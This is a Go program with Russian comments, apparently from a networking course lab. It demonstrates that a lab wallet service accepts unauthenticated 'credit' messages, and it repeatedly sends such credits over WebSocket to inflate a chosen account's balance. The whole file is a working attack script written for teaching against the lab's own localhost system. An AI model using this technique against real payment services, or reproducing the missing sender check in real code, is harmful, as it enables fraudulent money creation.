// Команда attacker — демонстрация уязвимости системы кошельков (лаба 16).
//
// Кошелёк принимает сообщение credit без проверки отправителя, поэтому любой,
// кто знает адрес кошелька и номер счёта, может бесконечно зачислять себе
// «деньги из ниоткуда». Эта программа раз в interval шлёт выбранному кошельку
// credit на заданный счёт. Баланс цели растёт, суммарные деньги в системе — тоже,
// что видно на фронте жертвы и на дашборде.
package main

import (
	"flag"
	"log"
	"time"

	"github.com/Cyber-Zhaba/net-lab16/proto"
	"github.com/gorilla/websocket"
)

func main() {
	target := flag.String("target", "127.0.0.1:9016", "адрес атакуемого кошелька host:port")
	to := flag.String("to", "", "счёт, который накручиваем")
	sum := flag.Int64("sum", 1000, "сколько зачислять за раз")
	interval := flag.Duration("interval", 2*time.Second, "период между зачислениями")
	flag.Parse()

	if *to == "" {
		log.Fatal("нужен -to: счёт, на который лить деньги")
	}

	log.Printf("атака на %s: счёт %s, +%d каждые %s", *target, *to, *sum, *interval)
	var total int64
	for {
		resp, err := rpc(*target, proto.Msg{Type: "credit", From: "hacker", To: *to, Sum: *sum})
		if err != nil {
			log.Printf("ошибка: %v", err)
		} else if resp.Type == "credit_ok" {
			total += *sum
			log.Printf("залито +%d, всего накручено %d", *sum, total)
		} else {
			log.Printf("кошелёк отклонил: %s", resp.Message)
		}
		time.Sleep(*interval)
	}
}

func rpc(addr string, req proto.Msg) (proto.Msg, error) {
	conn, _, err := websocket.DefaultDialer.Dial("ws://"+addr+"/ws", nil)
	if err != nil {
		return proto.Msg{}, err
	}
	defer conn.Close()
	conn.SetWriteDeadline(time.Now().Add(5 * time.Second))
	if err := conn.WriteJSON(req); err != nil {
		return proto.Msg{}, err
	}
	conn.SetReadDeadline(time.Now().Add(5 * time.Second))
	var resp proto.Msg
	if err := conn.ReadJSON(&resp); err != nil {
		return proto.Msg{}, err
	}
	return resp, nil
}
